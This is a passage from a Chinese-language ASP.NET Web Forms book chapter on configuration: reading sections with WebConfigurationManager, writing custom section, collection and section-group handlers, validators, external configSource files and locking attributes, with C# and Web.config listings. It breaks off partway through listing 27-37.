节处理程序类定义的属性使用标准的 C# 类型，这使得在代码中使用配置值变得容易。在清单 27-14 中，你可以看到一个更实际的示例，展示了如何使用节处理程序类获取特定值并对其执行操作。

***清单 27-14***。



在`Default.aspx.cs`文件中，一个更实际的配置节处理程序用法如下：

```csharp
using System.Collections.Generic;
using System.Web.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            if (DebugEnabled) {
                yield return "Debug is enabled";
            } else {
                yield return "Debug is disabled";
            }
        }

        private bool DebugEnabled {
            get {
                return (WebConfigurationManager
                    .GetWebApplicationSection("system.web/compilation")
                        as CompilationSection).Debug;
            }
        }
    }
}
```

我们定义了一个名为`DebugEnabled`的只读属性，它负责获取节处理程序对象并读取`Debug`属性的值。在将`GetWebApplicationSection`方法返回的`object`转换为`CompilationSection`类型时，我们并没有那么谨慎。当我们对项目测试体系有信心时，对此类转换会比较放松。而在与不太成熟的开发团队合作时，我们往往会更加谨慎。

### 使用完整配置

大多数情况下，您会像我们处理`compilation`节中的`debug`属性那样，查找特定配置节中某个属性的值。如果您想探索配置，可以使用`WebConfigurationManager.OpenWebConfiguration`方法，如清单 27-15 所示。

***清单 27-15***. 在`Default.aspx.cs`文件中使用`OpenWebConfiguration`方法

```csharp
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            Configuration config
                = WebConfigurationManager.OpenWebConfiguration(Request.Path);
            SystemWebSectionGroup group
                = config.SectionGroups["system.web"] as SystemWebSectionGroup;
            yield return string.Format("debug = {0}", group.Compilation.Debug);
            yield return string.Format("targetFramework = {0}",
                group.Compilation.TargetFramework);
            yield return string.Format("batch = {0}", group.Compilation.Batch);
        }
    }
}
```

`OpenWebConfiguration`方法接受一个路径参数，允许您指定读取配置的层级。我们使用了`Request.Path`属性来获取当前请求的路径。由于当前请求是针对`Default.aspx` Web 窗体的，因此这会请求向下到应用程序级`Web.config`文件的配置层次结构，但不包括任何`location`元素和文件夹级文件（这与我们在之前示例中工作的层级相同）。如果我们想要某个文件夹的配置，则使用我们在第 22 章中介绍的波浪号表示法，将该文件夹的路径作为参数提供。因此，例如参数`~/Admin`会考虑我们之前添加到`Web.config`文件中的`location`元素。`OpenWebConfiguration`方法返回一个`System.Configuration.Configuration`对象，该对象为我们提供了整个配置的概览，包括节组。在表 27-4 中，我们描述了`Configuration`类定义的最有用的成员。

表 27-4. `Configuration`类定义的成员

| 名称 | 描述 |
| --- | --- |
| `SectionGroups` | 返回一个按名称索引的`ConfigurationSectionGroup`对象集合 |
| `Sections` | 返回一个按名称索引的`ConfigurationSection`对象集合 |
| `GetSection(section)` | 返回指定节的`ConfigurationSection`对象 |
| `GetConfigurationGroup(group)` | 返回指定节组的`ConfigurationSectionGroup`对象 |

节组由节组处理程序类表示。例如，`system.web`节组由`SystemWebSectionGroup`表示，该组为其包含的每个节定义了属性。`Compilation`属性返回一个`CompilationSection`对象，如清单 27-16 所示。

***清单 27-16***. 在`Default.aspx.cs`文件中使用节组处理程序

```csharp
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            Configuration config
                = WebConfigurationManager.OpenWebConfiguration(Request.Path);
            SystemWebSectionGroup group
                = (SystemWebSectionGroup)config.SectionGroups["system.web"];
            CompilationSection secton = group.Compilation;
            yield return string.Format("debug = {0}", group.Compilation.Debug);
            yield return string.Format("targetFramework = {0}",
                group.Compilation.TargetFramework);
            yield return string.Format("batch = {0}", group.Compilation.Batch);
        }
    }
}
```

使用`Configuration`类与使用`WebConfigurationManager`类中的节略有不同，因为我们获取的对象类型是用于描述节和节组的基类。在清单 27-16 中，我们使用`Configuration`对象导航到`compilation`属性并枚举一些值，但这些基类也可用于枚举配置数据本身的结构。在表 27-5 中，您可以看到`ConfigurationSectionGroup`类定义的属性，该类是节组处理程序对象的基类。

表 27-5. `ConfigurationSectionGroup`类定义的属性

| 名称 | 描述 |
| --- | --- |
| `CurrentConfiguration` | 返回与此节组关联的`Configuration`对象。 |
| `Name` | 返回节组的名称。 |
| `IsDeclared` | 如果节组是在`OpenWebConfiguration`方法参数指定的层级定义的，则返回`true`。`false`值表示该节组是从更高级别的文件继承的。 |
| `SectionGroups` | 返回嵌套在此节组中的节组集合。 |
| `Sections` | 返回在此节组中定义的节集合。 |
| `Type` | 返回用作此节组处理程序的`ConfigurationSectionGroup`子类的名称。 |

`ConfigurationSection`类仅对实现节有用。在导航配置方面，它提供的帮助不多，除了`SectionInformation`属性，该属性返回一个`SectionInformation`对象，该对象使用表 27-6 中描述的成员包含有关该节的一些基本信息。

表 27-6. `ConfigurationSection`类定义的属性

| 名称 | 描述 |
| --- | --- |
| `IsDeclared` | 如果节是在`OpenWebConfiguration`方法参数指定的层级定义的，则返回`true`。 |



`false`值表示该节继承自更高级别的文件。  
| | `Name` | 返回节的名称。  
| | `Type` | 返回用作此节处理程序的`ConfigurationSection`子类的名称。  

我们可以使用`ConfigurationSection`和`ConfigurationSectionGroup`类的属性来遍历配置，如清单 27-17 所示。这种略显奇怪的编码方式是因为节组可以包含节和其他节组的混合。

***清单 27-17***. 在`Default.aspx.cs`文件中导航配置

```csharp
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles
{
    public partial class Default : System.Web.UI.Page
    {
        public IEnumerable<string> GetConfig()
        {
            Configuration config
                = WebConfigurationManager.OpenWebConfiguration(Request.Path);

            foreach (ConfigurationSectionGroup group in config.SectionGroups)
            {
                foreach (string str in processSectionGroup(group))
                {
                    yield return str;
                }
            }
        }

        private IEnumerable<string>
                processSectionGroup(ConfigurationSectionGroup group)
        {
            yield return string.Format("<b>Section Group: {0}</b>", group.Name);
            foreach (ConfigurationSectionGroup innerGroup in group.SectionGroups)
            {
                processSectionGroup(innerGroup);
            }
            foreach (ConfigurationSection section in group.Sections)
            {
                yield return string.Format("Section: {0}",
                    section.SectionInformation.Name);
            }
        }
    }
}
```

此示例生成配置中所有节组和节的完整列表。这仅在您将配置本身视为一个实体，而不是试图定位特定配置值时才需要执行。这是一种高级技术，我们发现它在定位配置错误问题时最为有用，即较低级别的配置文件以违背应用程序代码假设的方式覆盖了某个值。这种情况通常发生在连接字符串在全局级别定义，然后在应用程序或文件夹级别被覆盖时。

### 创建自定义配置节和节组

应用程序设置非常适合定义简单的键/值对，但对于更复杂的配置，您需要创建自己的节和节组。在本章的这一部分，我们将引导您完成整个过程，并向您展示定义自己元素的不同方法。

#### 创建简单的配置节

为了演示如何创建配置节，更容易的方法是逆向展示过程：从配置值的定义开始，然后回溯创建节处理程序类，最后定义节本身。在此示例中，我们将创建一个配置节，其中包含我们在创建新用户帐户时可能用于配置文件数据的默认值，类似于本章开头向您展示的应用程序设置。在清单 27-18 中，您可以看到我们希望在应用程序级别的`Web.config`文件中定义的元素。

***清单 27-18***. 在`Web.config`文件中为配置节设置值

```xml
<?xml version="1.0"?>

<configuration>
  <newUserDefaults city="Chicago" country="USA" language="English" regionCode="1"/>
  <!-- other configuration elements omitted for brevity-->
</configuration>
```

我们将创建一个名为`newUserDefaults`的配置节，它具有`city`、`country`、`language`和`regionCode`属性。这看起来似乎可以通过应用程序设置轻松实现，但您将了解到，配置节提供了一些有用且有趣的功能，使得额外的工作是值得的。

![image](img/sq.jpg) **提示** 如果您此时启动应用程序，将会看到一个错误，因为配置文件中的所有元素都需要由节定义和处理程序类支持，我们将在以下部分中创建这两者。

#### 创建节处理程序类

我们需要创建一个节处理程序类，以便从应用程序中读取属性的值。我们添加了一个名为`NewUserDefaultsSection.cs`的新类文件，并用它来定义清单 27-19 中所示的类。

***清单 27-19***. 在`NewUserDefaultsSection.cs`文件中创建节处理程序

```csharp
using System;
using System.Configuration;

namespace ConfigFiles
{
    public class NewUserDefaultsSection : ConfigurationSection
    {
        [ConfigurationProperty("city", IsRequired = true)]
        public string City
        {
            get { return (string)this["city"]; }
            set { this["city"] = value; }
        }

        [ConfigurationProperty("country", DefaultValue = "USA")]
        public string Country
        {
            get { return (string)this["country"]; }
            set { this["country"] = value; }
        }

        [ConfigurationProperty("language")]
        public string Language
        {
            get { return (string)this["language"]; }
            set { this["language"] = value; }
        }

        [ConfigurationProperty("regionCode")]
        [IntegerValidator(MaxValue = 5, MinValue = 0)]
        public int Region
        {
            get { return (int)this["regionCode"]; }
            set { this["regionCode"] = value; }
        }
    }
}
```

节处理程序类派生自`ConfigurationSection`类，该类定义在`System.Configuration`命名空间中。我们首先为要在`Web.config`文件中支持的每个属性定义属性。属性的名称通常与属性名匹配，并将首字母大写。您的属性名称应使其与哪些属性相关变得显而易见，但这只是一个约定，您可以使用任何名称。例如，表示`regionCode`属性的属性在我们的处理程序类中称为`Region`。

配置节的基础是`ConfigurationSection`类，它定义了一个`protected`集合，我们用它来存储正在处理的配置值。此集合可通过`this`索引器访问。我们必须实现每个属性，以便`set`和`get`块从此集合中分配和检索值，就像我们在清单 27-19 中所做的那样。

下一步是将`ConfigurationProperty`属性应用于每个属性。第一个参数是属性在配置文件中对应的属性名称。我们可以使用一些可选参数来优化属性行为，如表 27-7 所示。

表 27-7. 与`ConfigurationProperty`属性一起使用的参数

| 名称 | 描述 |
| --- | --- |
| `DefaultValue` | 指定如果在配置文件中未设置，则属性的默认值。 |
| `IsDefaultCollection` | 当配置节管理元素集合时使用。 |
| `IsRequired` | 当设置为`true`时，如果在此属性的层次结构中未定义值，则会抛出异常。 |



### 配置验证与自定义配置节

当我们请求一个配置对象时，ASP.NET Framework 会创建节处理程序类的新实例，并根据配置文件中指定的值设置属性值。如果配置文件中指定的值无法解析为属性的适当类型，ASP.NET Framework 将报告错误，但我们还可以通过使用验证属性（例如应用于`Region`属性的`IntegerValidator`属性）进一步限制我们愿意接受的值。`MinValue`和`MaxValue`参数指定了该属性可接受值的范围。如果配置文件中指定的值超出此范围或无法解析为`int`值，ASP.NET Framework 将报告错误。我们已在表 27-8 中描述了验证属性集，所有这些属性都可以在`System.Configuration`命名空间中找到。

表 27-8：配置验证类

| 名称 | 描述 |
| --- | --- |
| `CallbackValidator` | 用于执行自定义验证，我们将在下面演示。 |
| `IntegerValidator` | 用于验证`int`值。默认情况下，此属性接受`MinValue`和`MaxValue`参数定义范围内的值，但你可以将`ExcludeRange`参数设置为`true`来排除该范围内的值。 |
| `LongValidator` | 用于验证`long`值。定义与`IntegerValidator`相同的参数。 |
| `RegexStringValidator` | 用于确保`string`值与正则表达式匹配。表达式通过`Regex`参数指定。 |
| `StringValidator` | 用于对`string`值执行简单验证。`MinLength`和`MaxLength`参数约束值的长度，`InvalidCharacters`参数用于排除字符。 |
| `TimeSpanValidator` | 用于验证时间跨度。`MinValueString`和`MaxValueString`参数限制值的范围，以`0:30:00`形式表示。`MinValue`和`MaxValue`参数执行相同操作，但需要`TimeSpan`值。当设置为`true`时，`ExcludeRange`参数排除介于最小值和最大值之间的值。 |

`CallbackValidator`属性允许你定义静态方法并使用它们来验证配置值，如清单 27-20 所示。

**清单 27-20**：使用回调方法执行自定义验证

```csharp
using System;
using System.Configuration;

namespace ConfigFiles
{
    public class NewUserDefaultsSection : ConfigurationSection
    {
        [ConfigurationProperty("city", IsRequired = true)]
        [CallbackValidator(CallbackMethodName = "ValidateCity",
             Type = typeof(NewUserDefaultsSection))]
        public string City
        {
            get { return (string)this["city"]; }
            set { this["city"] = value; }
        }

        // ...其他属性因篇幅省略...

        public static void ValidateCity(object candidateValue)
        {
            string value = (string)candidateValue;
            if (value.ToLower() == "paris")
            {
                throw new Exception("City cannot be Paris");
            }
        }
    }
}
```

`CallbackValidator`属性的参数是`CallbackMethodName`和`Type`，用于指定在处理配置数据时应调用的方法。该方法必须是`static`，接受单个`object`参数，并且不返回结果。我们在当前类中指定了`ValidateCity`方法。

验证方法会接收从配置文件获取的值。该值已转换为应用了该属性的属性的类型。

由于我们将属性应用于`City`属性，我们知道`object`参数可以显式转换为`string`。验证方法通过抛出异常来指示值存在问题。（在我们的示例中，如果值为`Paris`，则抛出异常。）这是我们可以使用`RegexStringValidator`属性实现的效果，但我们想演示一个简单的验证。在实际项目中，你可以根据需要以任何方式验证值，尽管我们发现标准验证属性通常足以满足我们的需求。

#### 定义节

我们需要为 ASP.NET Framework 提供将所有内容整合在一起所需的信息，这通过在配置文件中定义节来实现，如清单 27-21 所示。

**清单 27-21**：在`Web.config`文件中定义配置节

```xml
<?xml version="1.0"?>

<configuration>
  <configSections>
    <section name="newUserDefaults" type="ConfigFiles.NewUserDefaultsSection"/>
  </configSections>

  <newUserDefaults city="Chicago" country="USA" language="English" regionCode="1"/>
  
  <!-- 其他配置元素因篇幅省略-->
  
</configuration>
```

`configSections`元素用于定义新的节和节组。我们正在定义一个新节，为此我们使用`section`元素。`section`元素定义了表 27-9 中所示的属性。

表 27-9：`configSections/section`元素定义的属性

| 名称 | 描述 |
| --- | --- |
| `allowDefinition` | 用于限制节可以定义的位置。值为`Everywhere`（节可以在配置层次结构中的任何位置定义）、`MachineToApplication`（节可以在从`Machine.config`到应用程序级`Web.config`文件的层次结构中定义）、`MachineToWebRoot`（在`Machine.config`或全局`Web.config`文件中）和`MachineOnly`（仅在`Machine.config`文件中）。如果省略该属性，则使用默认值`Everywhere`。 |
| `allowLocation` | 指定节是否可以在`location`元素中定义。默认值为`true`。 |
| `name` | 节的名称。 |
| `type` | 处理程序类的名称。 |

根据表 27-9，你可以看到我们定义了名称为`newUserDefaults`的节，指定了`NewUserDefaultsSection`处理程序类，并接受了`allowDefinition`和`allowLocation`属性的默认值。

![image](img/sq.jpg) **提示**：如果要防止应用程序级值被单个文件夹覆盖，必须将`allowDefinition`属性设置为`MachineToApplication`，并将`allowLocation`属性设置为`false`。

### 使用自定义配置节

剩下的就是测试我们的配置节，我们在`Default.aspx.cs`文件中进行测试，如清单 27-22 所示。该过程与配置层次结构中其他位置定义的内置节相同。

**清单 27-22**：从自定义配置节获取值

```csharp
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles
{
    public partial class Default : System.Web.UI.Page
    {
        public IEnumerable<string> GetConfig()
        {
            Configuration config
                = WebConfigurationManager.OpenWebConfiguration(Request.Path);
            NewUserDefaultsSection section
                = (NewUserDefaultsSection)config.Sections["newUserDefaults"];

            yield return string.Format("city = {0}", section.City);
            yield return string.Format("country = {0}", section.Country);
            yield return string.
```



`Format("language = {0}", section.Language);`  
`yield return string.Format("region = {0}", section.Region);`  
`}`  
`}`  
`}`  

我们通过名称访问配置节，并将结果对象转换为 `NewUserDefaultsSection` 类型，以便读取与我们定义的属性相对应的属性值。

### 创建集合配置节

许多配置节都以集合形式呈现，并通过 `add`、`remove` 和 `clear` 元素进行操作。在本章的这一部分，我们将向您展示如何创建自定义集合配置节。我们将从希望使用的配置元素开始，然后反向实现自定义节。在清单 27-23 中，您可以看到我们在 `Web.config` 文件中添加了新元素，用于定义一个城市集合。

**清单 27-23**。在 `Web.config` 文件中定义值集合

```
<?xml version="1.0"?>
<configuration>
  <configSections>
    <section name="newUserDefaults" type="ConfigFiles.NewUserDefaultsSection"/>
    <section name="places" type="ConfigFiles.PlacesSection"/>
  </configSections>

  <newUserDefaults city="Chicago" country="USA" language="English" regionCode="1"/>
  <places default="LON">
    <add code="NYC" city="New York" country="USA" />
    <add code="LON" city="London" country="UK" />
    <add code="PAR" city="Paris" country="France" />
  </places>

  <!-- 为简洁起见，省略了其他配置元素 -->
  
</configuration>
```

支持此类配置节的过程比基本节稍微复杂一些。我们首先创建一个类，用于表示 `add` 元素创建的每个数据项。清单 27-24 显示了 `Place.cs` 类文件的内容。

**清单 27-24**。`Place.cs` 文件的内容

```
using System;
using System.Configuration;

namespace ConfigFiles {
    public class Place : ConfigurationElement {
        [ConfigurationProperty("code", IsRequired = true)]
        public string Code {
            get { return (string)this["code"]; }
            set { this["code"] = value; }
        }

        [ConfigurationProperty("city", IsRequired = true)]
        public string City {
            get { return (string)this["city"]; }
            set { this["city"] = value; }
        }

        [ConfigurationProperty("country", IsRequired = true)]
        public String Country {
            get { return (string)this["country"]; }
            set { this["country"] = value; }
        }
    }
}
```

表示配置数据项的类派生自 `ConfigurationElement` 类，它定义了与 `add` 元素上的属性相对应的属性。在创建此类配置节时，`add` 元素可以定义表示数据所需的任何属性，这就是为什么本书示例中的 `add` 元素之间存在如此多差异的原因。我们的类定义了 `Code`、`City` 和 `Country` 属性。我们应用 `ConfigurationProperty` 属性将它们与 `add` 元素属性关联起来，就像本章前面为简单配置节所做的那样。

下一步是定义一个将保存 `Place` 元素的集合。这必须以特定方式完成，以便 ASP.NET 框架在处理配置数据时知道如何填充该集合。我们向项目添加了一个名为 `PlaceCollection.cs` 的类文件，其内容如清单 27-25 所示。

**清单 27-25**。`PlaceCollection.cs` 文件的内容

```
using System.Configuration;

namespace ConfigFiles {
    public class PlaceCollection : ConfigurationElementCollection {

        protected override ConfigurationElement CreateNewElement() {
            return new Place();
        }

        protected override object GetElementKey(ConfigurationElement element) {
            return ((Place)element).Code;
        }

        public new Place this[string key] {
            get { return (Place)BaseGet(key); }
        }
    }
}
```

基类是 `ConfigurationElementCollection`，它与 `System.Configuration` 命名空间中的其他类集成。我们只需重写 `CreateNewElement` 方法来创建项处理程序类（本例中为 `Place`）的新实例，并重写 `GetElementKey` 方法以返回一个键，该键将用于在集合中存储项——我们使用了 `Code` 属性。我们还添加了一个索引器，以便可以直接通过键请求项。基类已经定义了一个 `protected` 索引器，因此我们必须应用 `new` 关键字来隐藏基类实现。

现在我们已经有了项和集合处理程序类，可以创建节处理程序了。我们向项目添加了一个名为 `PlaceSection.cs` 的类文件，其内容如清单 27-26 所示。

**清单 27-26**。`PlaceSection.cs` 文件的内容

```
using System.Configuration;

namespace ConfigFiles {
    public class PlacesSection : ConfigurationSection {
        [ConfigurationProperty("", IsDefaultCollection = true)]
        [ConfigurationCollection(typeof(PlaceCollection))]
        public PlaceCollection Places {
            get { return (PlaceCollection)base[""]; }
        }

        [ConfigurationProperty("default")]
        public string Default {
            get { return (string)base["default"]; }
            set { base["default"] = value; }
        }
    }
}
```

管理配置节的所有复杂性都体现在集合和项处理程序类中。我们只需创建一个返回集合类实例的属性，并应用两个属性。`ConfigurationProperty` 属性应用时，`name` 为空字符串，`IsDefaultCollection` 参数设置为 `true`。这告诉 ASP.NET 框架，配置节中的 `add`、`remove` 和 `clear` 元素将应用于此集合。属性 getter 中也使用了空字符串，这是一种特殊的咒语，用于设置我们所需的集合。`ConfigurationCollection` 属性告诉 ASP.NET 框架应实例化哪个集合类来保存配置项。在我们的示例中，这是 `PlaceCollection` 类。

#### 定义节

最后一步是定义配置节，以便 ASP.NET 框架知道使用哪个处理程序类来处理数据。您可以在清单 27-27 中看到我们是如何完成此操作的。

**清单 27-27**。在 `Web.config` 文件中定义集合配置节

```
<?xml version="1.0"?>
<configuration>
  <configSections>
    <section name="newUserDefaults" type="ConfigFiles.NewUserDefaultsSection"/>
    <section name="places" type="ConfigFiles.PlacesSection"/>
  </configSections>

  <newUserDefaults city="Chicago" country="USA" language="English" regionCode="1"/>
  <places default="LON">
    <add code="NYC" city="New York" country="USA" />
    <add code="LON" city="London" country="UK" />
    <add code="PAR" city="Paris" country="France" />
  </places>
  
  <!-- 为简洁起见，省略了其他配置元素 -->
  
</configuration>
```

定义集合节不需要特殊属性。集合的性质和复杂性由节处理程序类管理。



### 使用集合配置节

在清单 27-28 中，你可以看到我们如何枚举集合内容，并使用 `default` 属性的值直接请求一个值。

***清单 27-28***. 在 `Default.aspx.cs` 文件中使用集合配置节

```
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            Configuration config
                = WebConfigurationManager.OpenWebConfiguration(Request.Path);

            PlacesSection places = (PlacesSection)config.Sections["places"];
            Place defaultPlace = places.Places[places.Default];
            yield return string.Format("The default is: {0} (City: {1}, Country: {2})",
                places.Default, defaultPlace.City, defaultPlace.Country);

            foreach (Place p in places.Places) {
                yield return string.Format("{0} {1}", p.City, p.Country);
            }
        }
    }
}
```

你可以通过启动应用程序并请求 `Default.aspx` Web 窗体来测试此代码，如图 27-6 所示。

![9781430242543_Fig27-06.jpg](img/9781430242543_Fig27-06.jpg)

图 27-6. 从集合配置节获取值

配置集合遵循与常规节相同的层次结构，这意味着层次结构中较低级别的配置文件可以使用 `add`、`remove` 和 `clear` 元素来更改集合的内容，如清单 27-29 所示。

***清单 27-29***. 在 `Web.config` 文件中使用 location 元素更改配置集合

```
...
<location path="Admin/FolderForm.aspx">
  <appSettings>
    <add key="defaultCity" value="London"/>
    <add key="defaultTimeZone" value="GMT"/>
  </appSettings>
  <places>
    <remove code="PAR"/>
    <add code="CHI" city="Chicago" country="USA"/>
  </places>
</location>
...
```

我们移除了 `Paris` 项，并为 `Chicago` 添加了一项。如果 `Admin/FolderForm.aspx` Web 窗体使用了 `places` 节，它将收到一组与 `Default.aspx` 不同的值。（我们可以在定义该节时使用 `allowLocation` 和 `allowDefinition` 属性来防止这种情况。）

### 创建配置节组

节组允许我们对配置文件应用一些结构，并将相关的节分组在一起。在本章的这一部分，我们的目标是能够以清单 27-30 所示的方式，在 `Web.config` 文件中表达我们的自定义节。

***清单 27-30***. 在 `Web.config` 文件中为自定义节使用节组

```
<?xml version="1.0"?>

<configuration>
  <configSections>
    <sectionGroup name="customDefaults" type="ConfigFiles.UserAndPlaceSectionGroup">
      <section name="newUserDefaults" type="ConfigFiles.NewUserDefaultsSection"/>
      <section name="places" type="ConfigFiles.PlacesSection"/>
    </sectionGroup>
  </configSections>

  <customDefaults>
    <newUserDefaults city="Chicago" country="USA" language="English" regionCode="1"/>
    <places default="LON">
      <add code="NYC" city="New York" country="USA" />
      <add code="LON" city="London" country="UK" />
      <add code="PAR" city="Paris" country="France" />
    </places>
  </customDefaults>

  <!-- 为简洁起见，省略了其他配置元素 -->

  <location path="Admin/FolderForm.aspx">
    <appSettings>
      <add key="defaultCity" value="London"/>
      <add key="defaultTimeZone" value="GMT"/>
    </appSettings>
    <customDefaults>
      <places>
        <remove code="PAR"/>
        <add code="CHI" city="Chicago" country="USA"/>
      </places>
    </customDefaults>
  </location>

</configuration>
```

这是一个简单得多的示例，因此我们在一个清单中定义了节组并使用了它。我们使用 `sectionGroup` 元素定义组，该元素定义了 `name` 和 `type` 属性。`name` 属性指定了用于在配置文件主体部分声明该组的元素名称，而 `type` 属性指定了处理程序类。我们指定了名称为 `customDefaults`，类名为 `UserAndPlaceSectionGroup`，该类定义在一个名为 `UserAndPlaceSectionGroup.cs` 的新类文件中，如清单 27-31 所示。

***清单 27-31***. `UserAndPlaceSectionGroup.cs` 文件的内容

```
using System.Configuration;

namespace ConfigFiles {
    public class UserAndPlaceSectionGroup : ConfigurationSectionGroup {

        [ConfigurationProperty("newUserDefaults")]
        public NewUserDefaultsSection NewUserDefaults {
            get { return (NewUserDefaultsSection)Sections["newUserDefaults"]; }
        }

        [ConfigurationProperty("places")]
        public PlacesSection Places {
            get { return (PlacesSection)Sections["places"]; }
        }
    }
}
```

节组处理程序类的目的是定义属性，这些属性提供对其包含的节的强类型访问。对我们来说，这意味着定义 `NewUserDefaults` 和 `Places` 属性，它们从 `Sections` 集合中检索值并将其转换为预期的类型。在清单 27-32 中，你可以看到我们如何使用节组处理程序类来获取其中一个节并显示其包含的值。

***清单 27-32***. 在 `Default.aspx.cs` 文件中使用节组处理程序类

```
using System.Collections.Generic;
using System.Web.Configuration;
using System.Configuration;

namespace ConfigFiles {
    public partial class Default : System.Web.UI.Page {

        public IEnumerable<string> GetConfig() {
            Configuration config
                = WebConfigurationManager.OpenWebConfiguration(Request.Path);

            UserAndPlaceSectionGroup group
                = (UserAndPlaceSectionGroup) config.SectionGroups["customDefaults"];
            PlacesSection places = group.Places;

            Place defaultPlace = places.Places[places.Default];
            yield return string.Format("The default is: {0} (City: {1}, Country: {2})",
                places.Default, defaultPlace.City, defaultPlace.Country);

            foreach (Place p in places.Places) {
                yield return string.Format("{0} {1}", p.City, p.Country);
            }
        }
    }
}
```

你不必使用节组。如果我们只是定义几个相关的自定义节，我们倾向于不使用它们。我们只在创建具有明显不同用途的节时才使用它们。

### 使用外部配置文件

`configSource` 属性允许我们将配置的各个部分放在不同的文件中。在一个大型项目中，应用程序级别的文件可能会变得复杂，尤其是在你定义自定义节和组时。能够将配置分解为多个文件可以使开发更容易。我们看到这种技术被用于让不同的开发团队负责整个配置的片段，从而避免解决对 `Web.config` 文件的冲突更新问题。

为了演示此功能，我们使用 Visual Studio 的 `Web 配置文件` 项模板向项目添加了一个名为 `AppSettings.config` 的新文件。



您可以在清单 27-33 中查看该文件的内容。

**清单 27-33.** `AppSettings.config` 文件的内容

```
<appSettings>
  <add key="dbConnectionString" value="DefaultConnection"/>
  <add key="defaultCity" value="New York"/>
  <add key="defaultCountry" value="USA"/>
  <add key="defaultLanguage" value="English"/>
</appSettings>
```

我们刚刚将 `appSettings` 元素及其子元素从 `Web.config` 文件复制到了 `AppSettings.config` 文件中（不包含 `xml` 或 `configuration` 元素）。然后，我们通过在 `Web.config` 文件中使用 `configSource` 属性，告知 ASP.NET 在哪里可以找到 `appSettings` 元素的内容，如清单 27-34 所示。通过这个简单的更改，我们成功地将部分配置移出了 `Web.config` 文件。

**清单 27-34.** 在 `Web.config` 文件中应用 `configSource` 属性

```
<?xml version="1.0"?>
<configuration>
  <!-- 为简洁起见，省略了其他配置元素 -->
  <appSettings configSource="AppSettings.config" />
  
  <system.web>
    <compilation debug="true" targetFramework="4.5" />
    <httpRuntime targetFramework="4.5" />
  </system.web>
  <!-- 为简洁起见，省略了其他配置元素 -->
</configuration>
```

`configSource` 属性存在一些限制。首先，它只能应用于配置节，而不能应用于节组或用于定义自定义节和组的 `configSection`、`sectionGroup` 和 `section` 元素。其次，每个外部文件只能用于定义一个配置节。例如，我们使用的 `AppSettings.config` 文件只能包含 `appSettings` 元素。对于每个想要移出 `Web.config` 文件的配置节，我们都必须创建和管理新的文件。即便如此，这仍然是一种简化配置文件管理并使文件结构符合组织结构的实用技术。

### 锁定配置节

在本章前面部分，我们解释了配置文件如何按层次结构排列并组合起来为应用程序创建配置。我们向您展示了如何使用 `allowDefinition` 和 `allowLocation` 属性来控制哪些节可以应用。然而，我们还可以更进一步，在定义值后将其锁定，以防止在配置层次结构的较低层级进行更改。这被称为配置的*锁定*部分。用于锁定的属性在表 27-10 中进行了描述。

表 27-10. 锁定属性

| 名称 | 描述 |
| --- | --- |
| `lockAllAttributesExcept` | 阻止在配置层次结构的较低层级对除指定元素之外的所有元素进行更改。多个元素之间用逗号分隔。 |
| `lockAllElementsExcept` | 阻止在较低层级对除指定子元素之外的子元素进行更改。 |
| `lockAttributes` | 阻止在较低层级对指定属性进行更改。 |
| `lockElements` | 阻止在较低层级对指定子元素进行更改。 |
| `lockItem` | 阻止某个项，以防止其所有属性和子元素在较低层级被更改。 |

锁定属性可以应用于任何配置节，但不能用于节组。在清单 27-35 中，您可以看到我们如何将锁定属性应用于 `Web.config` 文件。

**清单 27-35.** 对 `Web.config` 文件应用锁定

```
...
<customDefaults>
  <newUserDefaults city="Chicago" country="USA" language="English"
       regionCode="1"lockAllAttributesExcept="language"/>
  <places default="LON"lockItem="true">
    <add code="NYC" city="New York" country="USA" />
    <add code="LON" city="London" country="UK" />
    <add code="PAR" city="Paris" country="France" />
  </places>
</customDefaults>
...
```

我们将 `lockAllAttributesExcept` 属性应用于 `newUserDefaults` 节，并指定只有 `language` 属性可以在较低层级的配置中被更改。由于我们处理的是应用程序级别的 `Web.config` 文件，因此该锁定适用于 `location` 元素和文件夹级别的 `Web.config` 文件。我们将 `lockItem` 属性应用于 `places` 节，其效果是阻止对 `places` 元素的属性或子元素进行任何更改。

![image](img/sq.jpg) **提示** 您还可以加密配置节，这样您就可以在 `Web.config` 文件中包含敏感信息（例如配置字符串中的数据库凭据），而无需担心被他人看到。您可以在 `http://msdn.microsoft.com/en-us/library/53tyfkaw(v=vs.100).aspx` 获取详细说明。

为了演示这些属性的效果，我们编辑了 `Web.config` 文件中的 `location` 属性，如清单 27-36 所示。（我们也可以通过文件夹级别的 `Web.config` 文件达到同样的效果。）

**清单 27-36.** `/Admin/Web.config` 文件的内容

```
...
<location path="Admin/FolderForm.aspx">
  <customDefaults>
    <newUserDefaults language="French" regionCode="2" />
    <places default="NYC">
      <add code="CHI" city="Chicago" country="USA" />
    </places>
  </customDefaults>
</location>
...
```

`location` 元素违反了我们在清单 27-35 中应用的两个锁定。`newUserDefaults` 属性定义了 `regionCode`，而 `places` 元素包含一个 `add` 子元素。锁定只有在您请求其所应用元素的较低层级定义时才会被评估。这意味着，`location` 元素中的问题只有在 `/Admin/FolderForm.aspx` Web 窗体请求 `newUserDefaults` 或 `places` 元素时才会被检测到并报告（而且，即使在那时，也只会报告所请求节相关的锁定问题）。

![image](img/sq.jpg) **警告** 配置节评估方式的一个重要影响是，您必须进行彻底测试，以确保在部署应用程序时，较低层级的配置不会违反锁定。

在清单 27-37 中，您可以看到我们如何更新 `/Admin/FolderForm.aspx.cs` 代码隐藏文件，以请求我们应用了锁定的两个配置节。

**清单 27-37.** 在 `/Admin/FolderForm.aspx.cs` 代码隐藏文件中请求锁定的配置节

```
using System.Collections.Generic;
using System.Web.Configuration;

namespace ConfigFiles.Admin {
    public partial class FolderForm : System.Web.UI.Page {
        public IEnumerable<string> GetConfig() {

            NewUserDefaultsSection defaults
                = (NewUserDefaultsSection)WebConfigurationManager
                      .GetSection("customDefaults/newUserDefaults");
